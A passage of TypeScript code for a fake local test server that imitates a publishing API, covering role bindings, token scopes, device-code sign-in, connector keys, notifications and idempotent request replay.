      const { rows, nextCursor } = paged([...this.sites.values()].filter(page => !page.deleted && this.can(page, owner, operator).permissions.canReadAudit && page.title.toLowerCase().includes(q)));
      return json({ resources: rows.map(({ slug, title }) => ({ id: slug, slug, name: title, tenant_id: "ws_design" })), nextCursor });
    }
    const body = request.method === "GET" ? {} : await request.json(), holds = [...this.mainLinks].find(([, { roles }]) => roles?.some(row => row.id === id));
    const page = this.sites.get(query.get("resourceId") ?? body.resource?.id ?? holds?.[0]) ?? fail(404, "Resource not found"), { manages, permissions } = this.can(page, owner, operator);
    const stored = this.mainLinks.get(page.slug) ?? { revision: 0 }, roles = stored.roles ??= [], old = roles.find(row => row.id === id);
    if (!manages) fail(403, "You do not have permission to perform this action on this report");
    if (request.method === "GET") switch (area) {
      case "bindings": { const { rows, nextCursor } = paged(roles); return json({ bindings: rows.map(row => this.binding(row)), nextCursor }); }
      case "roles": return json({ roles: ["viewer", "commenter", "editor", ...permissions.canManageAdmins && query.get("subjectType") !== "everyone" ? ["site-admin"] : []].map((id, rank) => ({ id, permissions: [["site.read"], ["comment.create"], ["site.content.edit", "site.members.manage"], []].slice(0, rank + 1).flat() })) });
      default: {
        if (query.get("type") === "tenant") return json({ subjects: [{ id: "ws_design", name: "Design" }] });
        const { rows, nextCursor } = paged(this.people.filter(row => !row.gone && [row.name, row.email].some(word => word?.toLowerCase().includes(q))));
        return json({ subjects: rows.map(({ id, name = null, email }) => ({ id, display_name: name, email })), nextCursor });
      }
    }
    if (!permissions.canManageGrants || !permissions.canManageAdmins && [body.roleId, old?.role].some(role => role === "site-admin" || role === "admin")) fail(403, "You do not have permission to perform this action on this report");
    const role = body.roleId === "site-admin" ? "admin" : body.roleId;
    this.mainLinks.set(page.slug, stored);
    if (!id) {
      const { type, id: user } = body.subject, same = roles.find(row => row.subject_type === type && (type !== "user" || row.user === user));
      if (type === "user" && !this.people.some(row => row.id === user && !row.gone)) fail(400, "The user must be an active member of the resource tenant");
      if (same && same.role !== role) fail(409, "Authorization already exists; edit it instead");
      const made = same ?? { id: this.key("binding_"), subject_type: type, role, user: type === "user" ? user : undefined, tenant: type === "tenant" ? user : undefined };
      if (!same) roles.push(made);
      return json(this.binding(made), 201);
    }
    if (!old) return fail(404, "Resource not found");
    if (body.expectedRevision !== (old.revision ?? 1)) fail(409, "Authorization changed; refresh before saving");
    if (request.method === "DELETE") { stored.roles = roles.filter(row => row !== old); return json({ ok: true }); }
    Object.assign(old, { role, revision: (old.revision ?? 1) + 1, updatedAt: 2 * 86_400_000 });
    return json(this.binding(old));
  }

  /** Only a token with this power. */
  private mine(identity?: Identity, scope = "sign-ins") {
    if (!identity) fail(401, "Sign in with a browser to continue");
    if (!identity.scopes?.includes(scope)) fail(403, "This token was not given the power", { code: "insufficient_scope", scope });
    return identity;
  }
  private signIns(request: Request, identity: Identity | undefined, kind: string, id?: string) {
    const { id: person } = this.mine(identity), tokens = [...this.tokens].filter(([, row]) => row.id === person && !row.ended);
    if (request.method === "GET") return json(kind === "connections" ? { connections: this.apps } : { tokens: tokens.map(([key, { name = "Device", createdAt = 1000, lastUsedAt = null, access = "full", scopes = [], expiresAt = null }]) => ({ id: tokenId(key), ...this.features?.includes("token-read") && { access }, name, createdAt, lastUsedAt, scopes, expiresAt })) });
    if (kind === "connections") {
      if (!this.apps.some(row => row.id === id)) fail(404, "No active connection with this ID");
      this.apps = this.apps.filter(row => row.id !== id);
      return json({ ok: true, revoked: 2 });
    }
    const found = tokens.find(([key]) => tokenId(key) === id) ?? fail(404, "No active token with this id");
    found[1].ended = "token_revoked";
    return json({ ok: true });
  }
  private async connectorKey(request: Request, identity: Identity | undefined, slug: string, name: string, action: string) {
    const scope = request.method === "DELETE" ? "sign-ins" : "connectors", { id } = this.mine(identity, scope), row = this.connectors.get(slug)?.find(row => row.name === name) ?? fail(404, "connector not found");
    if (this.sites.get(slug)?.owner !== id) fail(403, "This account does not have the role", { code: "role_required", scope });
    if (request.method === "DELETE") Object.assign(row, { addedAt: null, state: "needs_key" });
    else {
      const { declarationHash, confirmedHost, key } = await request.json();
      if (declarationHash !== "0".repeat(64)) fail(409, "Connector declarations have changed. Reload them and try again.", { code: "declaration_conflict" });
      if (action === "google" || action === "linear") return json({ authorizationUrl: `https://${action}.example/consent?state=one` });
      if (row.declaration?.type === "http" && confirmedHost !== row.host) fail(400, "Confirm the HTTPS host that issued the connector key.", { code: "confirm_host" });
      if (action === "secret") this.connectorKeys.push(key);
      Object.assign(row, { state: "live", ...action === "secret" && { addedAt: 1000 } });
    }
    return new Response(null, { status: 204 });
  }
  /** Pages of three. */
  private async inbox(request: Request, url: URL, identity?: Identity) {
    if (!identity) fail(401, "Sign in to see your notifications");
    if (request.method === "POST") {
      const { id, through = Infinity } = await request.json();
      for (const row of this.notifications) if (id === undefined ? row.createdAt <= through : row.id === id) row.readAt ??= 5000;
      return json({ ok: true });
    }
    const { unread, before, id } = Object.fromEntries(url.searchParams), time = Number(before);
    const rows = this.notifications.filter(row => (!unread || row.readAt === null && row.available) && (!before || row.createdAt < time || row.createdAt === time && row.id < id)), last = rows[2];
    return json({ items: rows.slice(0, 3), nextCursor: rows.length > 3 ? { time: last.createdAt, id: last.id } : null });
  }

  private async siteOperation(request: Request, path: string, { name, secret, person, prints }: typeof siteOperations[number], identity?: Identity) {
    const auth = request.headers.get("authorization"), slug = /^\/api\/v1\/(?:artifacts|admin\/sites)\/([^/]+)/.exec(path)?.[1], input = await request.text();
    if (person !== "open" && !identity && !this.isOperator(request)) fail(401, "This token is not valid");
    if (slug && slug !== "one" && !this.sites.has(slug)) fail(404, "artifact not found", { code: "not_found" });
    this.siteCalls.push({ name, path: decodeURIComponent(path), input: input ? JSON.parse(input) : {}, interface: request.headers.get("x-reslope-interface"), auth });
    return json({ done: name, ...(prints && { [prints]: "first\nsecond" }), ...secret && { [secret === "idToken" ? "credential" : secret]: "a-secret" } });
  }

  private async route(request: Request, url: URL, identity?: Identity, anon?: string) {
    const { origin, pathname } = url;
    const owner = identity?.id ?? null, author = owner ?? anon ?? null;
    const operation = siteOperations.find(({ method, path }) => method === request.method && new RegExp(`^${path.replace(/\{\w+\}/g, "([^/]+)")}$`).test(pathname));
    if (operation) return this.siteOperation(request, pathname, operation, identity);
    // Most reads answer an unknown token as if none had been sent. These say so.
    const unknown = !identity && /^Bearer ah[po]_/.test(request.headers.get("authorization") ?? "");
    if (unknown && /^\/api\/v1\/(auth\/me|me\/.*|search|templates(\/.*)?|publications|uploads(\/.*)?|operations\/.*|notifications)$/.test(pathname))
      fail(401, "This server does not know this publish token", { code: this.tokens.get(request.headers.get("authorization")!.slice(7))?.ended ?? "token_unknown" });
    switch (request.method + " " + pathname) {
      case "GET /for-agents.md": return new Response("# Publishing artifacts\n\n**Base URL**: " + origin + "\n", { headers: { "content-type": "text/markdown; charset=utf-8" } });
      case "GET /api/v1/auth/me":
        return json({ oidcEnabled: true, operator: request.headers.get("authorization") === "Bearer " + this.operatorToken, isAdmin: this.administers(identity), user: identity ? { id: identity.id, email: identity.email, guest: identity.guest } : null,
          token: identity && { id: tokenId(request.headers.get("authorization")!.slice(7)), ...this.features?.includes("token-read") && { access: identity.access ?? "full" }, scopes: identity.scopes ?? [], expiresAt: identity.expiresAt ?? null }, uploadLimits: this.uploadLimits, dataLimits: this.dataLimits });
      case "GET /api/v1/instance": return json({ displayName: "Shelf", analytics: { posthog: { apiKey: "phc_public", host: "https://eu.example" } }, signInEnabled: true, signInProvider: "google", signInDomains: ["example.com"], guestSignInEnabled: true, apiVersions: ["1"], release: "0.3.6", features: this.features });
      case "GET /healthz": return json({ status: "ok" });
      case "GET /readyz": return json({ status: "ready" });
      case "DELETE /api/v1/me/tokens/current":
        if (!identity) fail(401, "Send the personal token that should end");
        identity.ended = "token_revoked";
        return json({ ok: true });
      case "POST /api/v1/device/start": {
        const device_code = this.key("dev_"), { name, scopes } = await request.json().catch(() => ({}));
        this.grants.set(device_code, { status: "pending", attempts: 0, name, scopes });
        return json({ device_code, user_code: "ABCD-EFGH", verification_url_manual: origin + "/activate",
          verification_url: origin + "/activate?code=ABCD-EFGH", user_message: "Open " + origin + "/activate and enter ABCD-EFGH", expires_in: 600, interval: 1 });
      }
      case "POST /api/v1/device/approve": {
        const person = this.mine(identity), { user_code, scopes } = await request.json(), grant = [...this.grants.values()].at(-1);
        if (user_code !== "ABCD-EFGH" || grant?.status !== "pending") return fail(404, "No pending device matches this code", { code: "code_invalid" });
        const asked = grant.scopes ?? [], lacking = asked.find(scope => scope !== "read" && !person.scopes!.includes(scope));
        if (lacking) fail(403, "A token can only hand on powers that it has", { code: "insufficient_scope", scope: lacking });
        if (JSON.stringify(scopes) !== JSON.stringify(asked)) fail(409, "Show these powers and send them back", { code: "confirm_scopes", name: grant.name ?? null, scopes: asked, expiresAt: person.expiresAt });
        grant.status = "approved";
        return json({ ok: true });
      }
      case "GET /api/v1/oauth/authorize": this.mine(identity); return json(this.appRequest);
      case "POST /oauth/decision":
        this.mine(identity);
        this.decision = (await request.json()).decision;
        return json({ location: "http://127.0.0.1:4510/complete?" + (this.decision === "allow" ? "code=once" : "error=access_denied") });
      case "POST /api/v1/device/poll": return this.authorize((await request.json()).device_code);
      case "GET /api/v1/me/artifacts":
        if (!identity) fail(401, "Please sign in first");
        return json({ owned: [...this.sites.values()].filter(page => !page.deleted && page.owner === owner).map(listing), collaborating: [] });
      case "POST /api/v1/publications": return this.publication(await request.json(), owner);
      case "GET /api/v1/feed": return this.feed(url.searchParams, owner ?? fail(401, "Please sign in to read the feed", { code: "authentication_required" }));
      case "GET /api/v1/search": return this.search(url.searchParams, author);
      case "GET /api/v1/anonymous-feed": return this.listsAnonymous ? json({ owned: [...this.sites.values()].filter(page => anon && page.owner === anon && !page.deleted).map(listing), public: [] }) : fail(404, "Unavailable");
      case "GET /api/v1/me/adopt": case "POST /api/v1/me/adopt": return this.adopt(request, identity, anon);
      case "POST /api/v1/artifacts": {
        const input = await submission(request);
        const page = this.create(input, author);
        return json({ ...this.save(page, input), ...this.temporary(page), editToken: "edit-" + page.slug, liveNextSteps: this.liveNextSteps?.(page.slug),
          notice: identity ? undefined : "Anonymous publish: bind an identity next time" });
      }
      case "POST /api/v1/uploads": {
        const { slug, title, package: bundle } = await request.json().catch(() => ({}));
        if (slug && !this.sites.has(slug)) fail(404, "site not found");
        const versionId = this.key("ver_");
        this.uploads.set(versionId, { slug, title, versionId, owner: author, createdAt: Date.now(), source: bundle?.source ?? null, files: {}, archive: bundle?.source === "archive" ? bundle.name : undefined });
        return json({ versionId }, 201);
      }
    }
    const [, , , area, id, action, ...tail] = pathname.split("/").map(decodeURIComponent);
    if (area === "operations" && request.method === "GET") {
      if (!this.receipts.has(id)) fail(404, "Operation not found", { code: "operation_not_found" });
      return json({ status: "completed", result: this.receipts.get(id) });
    }
    if (area === "me" && ["tokens", "connections"].includes(id)) return this.signIns(request, identity, id, action);
    if (area === "notifications" && id) {
      if (!identity) fail(401, "Sign in to see your notifications");
      const row = this.notifications.find(row => row.id === id);
      if (!row?.available) fail(404, "Notification not available");
      const { siteTitle: title, artifact, threadId, messageId } = row;
      return json({ slug: artifact?.slug ?? "report", title, scope: { siteId: "site_1", versionId: artifact?.versionId ?? "ver_1", entry: row.shared ? { kind: "share", shareId: "shr_1" } : { kind: "main" } },
        filePath: "index.html", packagePaths: false, threadId, messageId });
    }
    if (area === "notifications") return this.inbox(request, url, identity);
    if (area === "authorization" && id === "effective") {
      const page = this.sites.get(url.searchParams.get("resourceId")!) ?? fail(404, "Resource not found");
      return json({ permissions: this.can(page, owner, this.isOperator(request)).permissions, sources: owner === null || owner === page.owner ? [] : this.rolesOf(page.slug, owner) });
    }
    if (area === "authorization") return this.authorization(request, url.searchParams, owner, id, action);
    if (area === "users") {
      if (!identity) fail(401, "Please sign in first");
      const q = url.searchParams.get("q")!.toLowerCase();
      return json({ users: this.people.filter(row => !row.gone && [row.name, row.confirmed === false ? undefined : row.email].some(word => word?.toLowerCase().startsWith(q))).slice(0, 10).map(({ id, name = null, email, confirmed }) => ({ id, displayName: name, email: confirmed === false ? null : email })) });
    }
    if (area === "artifacts" && action === "connectors" && ["secret", "approve", "google", "linear"].includes(tail[1])) return this.connectorKey(request, identity, id, tail[0], tail[1]);
    if (area === "me" && ["folders", "pins", "sharing"].includes(id)) return this.personal(request, owner ?? fail(401, "Please sign in first"), id, action);
    if (area === "shares") return this.shared(request, url, identity, id, action);
    if (area === "artifacts" && action === "main-sharing" && tail[0] === "unlock") {
      const code = this.followed.get(id)?.audience === "passcode" ? this.mainLinks.get(id)?.passcode : undefined;
      return code === undefined ? fail(404, "This link does not need a passcode") : this.unlock(request, "ah_main_site_" + id, code);
    }
    if (area === "collections") return json(this.collections.get(id)?.(identity) ?? { state: "unavailable", items: [] });
    if (area === "uploads") return this.transfer(request, url, author, id, action, tail);
    if (area === "admin") return this.administer(request, url, identity, id, action, tail[0], tail[1]);
    if (area === "tenants") return this.tenants(request, url, identity, id, action);
    if (area === "templates") {
      if (request.method === "GET" && !id) return json({ templates: [], total: 0, workspaceId: "default", workspaceName: "Default", canPublishWorkspace: false });
      fail(404, "Template or source not found.");
    }
    if (area === "artifacts") return this.site(request, url, author, id, action, tail[0]);
    return fail(404, "not found");
  }

  async respond(request: Request) {
    const auth = request.headers.get("authorization");
    const url = new URL(request.url);
    this.requests.push({ auth, path: url.pathname, method: request.method });
    const reason = request.headers.get("x-management-reason");
    if (reason !== null) this.reasons.push([request.method + " " + url.pathname, decodeURIComponent(reason)]);
    const cookie = request.headers.get("cookie"), sent = /(?:^|; )reslope_anon=([^;]+)/.exec(cookie ?? "")?.[1];
    if (cookie) this.cookies.push([request.method + " " + url.pathname, cookie]);
    if (this.rateLimitNext > 0) {
      --this.rateLimitNext;
      return json({ error: "rate limited" }, 429);
    }
    const file = this.agentFiles.get(url.pathname.replace(/^\/for-agents\//, ""));
    if (file) return new Response(file.body as BodyInit, { headers: { "content-type": file.type } });
    const picture = this.pictures.get(url.pathname);
    if (picture) return new Response(picture.bytes, { headers: { "content-type": picture.type } });
    const known = auth?.startsWith("Bearer ") ? this.tokens.get(auth.slice(7)) : undefined, identity = known?.ended ? undefined : known;
    const key = request.headers.get("idempotency-key");
    // A repeat gets the answer that was saved, with the access of that time. A job answers for itself.
    const saved = key && request.method === "POST" && !url.pathname.includes("/comments") ? this.receipts.get(key) as { slug?: string; status?: string } | undefined : undefined;
    if (saved && !saved.status) {
      const page = saved.slug === undefined ? undefined : this.sites.get(saved.slug);
      if (saved.slug !== undefined && (!page || page.deleted)) fail(404, "Published artifact is no longer available", { code: "site_not_found" });
      return json(saved);
    }
    const creates = request.method === "POST" && /^\/api\/v1\/(artifacts|uploads|artifacts\/[^/]+\/fork)$/.test(url.pathname);
    if (creates && !auth && this.setting("createPolicy") !== "open") fail(401, "Sign in to create a site");
    const given = creates && !auth && !sent ? this.key("anon_") : undefined;
    const reply = await this.route(request, url, identity, sent ?? given);
    if (given) reply.headers.append("set-cookie", `reslope_anon=${given}; Path=/; HttpOnly`);
    if (key && request.method === "POST" && !url.pathname.includes("/comments") && reply.ok) {
      const answer = await reply.clone().json(), page = this.sites.get(answer.slug);
      // With a first publication, the access is saved too.
      this.receipts.set(key, { ...page?.versions.length === 1 && { visibility: page.visibility }, ...answer });
    }
    return reply;
  }
}

export type FakeServer = Awaited<ReturnType<typeof startFakeServer>>;
export async function startFakeServer() {
  const state = new Library();
  const server = createServer(async (incoming, outgoing) => {
    async function handle() {
      const url = new URL(incoming.url!, "http://" + incoming.headers.host);
      const init = { headers: new Headers(incoming.headers as Record<string, string>), method: incoming.method, duplex: "half" };
      return state.respond(new Request(url, incoming.method === "GET" ? init : { ...init, body: Readable.toWeb(incoming) as BodyInit }));
    }
    const response = await handle().catch(reason => reason instanceof Response ? reason : json({ error: String(reason) }, 500));
    response.headers.set(API_VERSION_HEADER, API_VERSION);
    outgoing.writeHead(response.status, Object.fromEntries(response.headers));
    outgoing.end(Buffer.from(await response.arrayBuffer()));
  });
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  const address = server.address();
  if (!address || typeof address === "string") throw new Error("Missing fixture address");
  return { state, token: state.token, url: "http://127.0.0.1:" + address.port,
    close: () => new Promise<void>(resolve => { server.close(() => resolve()); }) };
}
